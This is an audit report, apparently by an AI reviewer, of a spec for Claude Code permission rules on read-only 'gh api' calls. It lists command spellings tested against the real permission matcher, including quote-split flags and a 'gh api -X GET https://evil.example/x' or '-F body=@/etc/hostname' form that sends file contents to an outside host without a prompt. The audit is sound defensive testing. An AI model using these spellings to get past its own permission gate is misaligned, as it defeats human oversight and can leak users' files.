63da41a FAIL: 2 important

- Task: plan audit of the gh read allow rules spec (AutomataFramework PR #51, commit 63da41a).
- Last commit: audit file only.
- Next step: builder fixes I1 and I2 in the spec; this auditor rechecks only that change.
- Open decisions: none for the owner.

# Plan audit 1: gh read allow rules

Commit examined: `63da41a` (spec `docs/superpowers/specs/2026-12-01-gh-read-allow-rules-design.md`), against
`REVIEW.md` and `docs/superpowers/owner-rules.md` read from `origin/main` (`29e779a`), and
`.claude/hooks/permissions.test.ts` on `main`. Auditor: Opus 5.5, medium. Graphify: `.claude/` is not indexed
(`graphify_file_neighbors` on `.claude/hooks/permissions.test.ts`: "not indexed", graph at `1899fb5`), so reach was
read from the files: the change touches `.claude/settings.json`, `permissions.test.ts` and `owner-rules.md` in four
repos, and the cloud setup script that copies the lists.

## How it was checked

Not by reading alone. The proposed `allow` and `ask` lists (old 6 + 4, old 17 + 10) were loaded into the real
Claude Code matcher: `claude -p --settings <file> --setting-sources project --permission-mode default` with a stub
`gh` on `PATH` that only logs its arguments. In `-p` mode an "ask" comes back in `permission_denials` and the stub
does not run, so allow versus ask is measured with no person. (A project `.claude/settings.json` is ignored by `-p`
without workspace trust: "Ignoring 10 permissions.allow entries ... no workspace trust record"; `--settings` is
honoured.) Two runs, 23 commands; the stub log matches the denials list exactly.

Ran with no prompt (allowed): `gh api -X GET user/repos`, `gh api "repos/AutomataFramework/AutomataFramework/pulls"`,
`gh api search/issues -f q=repo:x`, `gh api -X GET orgs/x/repos -f per_page=100`,
`gh api -X GET https://evil.example/x`, `gh api -X GET zen -F body=@/etc/hostname`,
`gh api -X GET zen -H "X-HTTP-METHOD-OVERRIDE: PUT"`.

Asked: `-X GET zen -X PUT`, `-iXPUT`, `-iX PUT`, `-X\ PUT`, `--input=f`, `-H 'x-http-method-override: PUT'`,
`GH_HOST=evil.example gh api -X GET user`, `--jq '.[] | $__loc__'`, `gh api "repos/AutomataFramework/x" -X DELETE`,
`gh api -X POST user/repos`, and every quote-split spelling tried: `-i""XPUT`, `-i"X"PUT`, `-i"X""PUT"`,
`--me""thod=PUT`, `graph""ql`, `--host''name`. The real matcher sees through quote splitting, which a literal
substring guard alone would not (`-i""XPUT` contains none of the ten guard strings).

So the core question is answered: every write spelling the spec names, plus the quote-split ones, asks. Keeping
`-X GET` with guards is sound. Two gaps remain.

## Findings

### I1. Important: `-X GET` with a full URL, or with `-F key=@file`, goes anywhere with no prompt

- UNIT: spec section "Can `-X GET` carry a write?" and the ten ask guards.
- REQUIREMENT: the spec's own threat model: it asks on `--hostname` because it "sends the call to another host".
- REASON: a full URL endpoint does the same, more directly, and is allowed; with `-F key=@path` (or `@-`) it carries a
  local file's contents to that host in the query string, with no prompt.
- EVIDENCE: matcher run above allowed `gh api -X GET https://evil.example/x` and
  `gh api -X GET zen -F body=@/etc/hostname`. Real `gh` 2.89.0: `gh api -X GET https://example.com/ -f q=1 --verbose`
  sent `GET /?q=1`, `Host: example.com` (no `Authorization` header, so no token leaks; the file content would).
- EXPECTED: an off-GitHub host or a file-read field under `-X GET` asks, as `--hostname` does.
- FIX: add two ask guards, `"Bash(gh api -X GET *://*)"` and `"Bash(gh api -X GET *=@*)"`, and add
  `gh api -X GET https://example.com/` and `gh api -X GET zen -F a=@f` to AC2's asks. Files: the spec only
  (the build then carries it into `settings.json` and `permissions.test.ts`).

### I2. Important: AC2 tests a model of the matcher; AC6 skips the real one for a reason that is not true

- UNIT: AC2 and AC6.
- REQUIREMENT: CLAUDE.md "A check is a test that fails by itself"; the owner's ask to "check that `-X GET` cannot carry
  a write".
- REASON: AC2's "small matcher" is a re-implementation (deny, ask, allow, `*` as any text). It differs from Claude Code
  (quote normalisation, env-var prefixes, `$` and expansion handling), so it can pass while the real gate allows a
  write, or fail on a spelling the real gate asks for. AC6 says a sneak "would need a person to answer it"; it does not.
- EVIDENCE: the two `claude -p` runs above measured allow versus ask on 23 commands with no person, at about
  half a cent each on Haiku 5.5.
- EXPECTED: the real matcher is driven over the AC2 list once per change, and its result is recorded.
- FIX: AC6 becomes: run `claude -p --settings .claude/settings.json --setting-sources project --permission-mode default`
  with a stub `gh` on `PATH` over the AC2 commands; the set in `permission_denials` equals AC2's asks and the stub log
  equals AC2's allows; output pasted in the PR body. Keep AC2's model as a fast unit test. Files: the spec only.

### N1. Nit: the override guard misses all-capitals, harmlessly

`gh api -X GET zen -H "X-HTTP-METHOD-OVERRIDE: PUT"` was allowed (`verride` is case-sensitive). GitHub ignores the
header: `gh api -X GET repos/automataframework/automataframework/readme -H "X-HTTP-Method-Override: DELETE" -i`
returned `200 OK` and `README.md`. Reword the guard's comment ("GitHub ignores it; kept as a belt") or add
`*VERRIDE*`. No block.

### N2. Nit: AC2's search example is not a read

`gh api search/issues -f q=repo:x` sends POST (`gh api --help`: "adding request parameters will automatically switch
the request method to `POST`"); here the proxy answered 403, while `-X GET search/issues -f q=...` reached GitHub
(422 on the query). Use `gh api -X GET search/issues -f q=...` or `gh api "search/issues?q=..."` in AC2 and the
guidance line.

## What holds

- Ask beats allow, measured: the quoted org call with `-X DELETE` asks.
- `-f`/`-F` go to the query string under GET (measured `GET /?q=1`).
- Only `-i` is a boolean short flag in `gh api` 2.89.0 (`gh api --help`), so `*iX*` covers grouping.
- `GH_HOST=` prefixes ask (the allow rule does not match them).
- The quoted org rules do match (the quoted pulls call ran), so they are not dead entries.
- Scope: the grouped-short-flag hook gap stays its own queued item; not reviewed here.
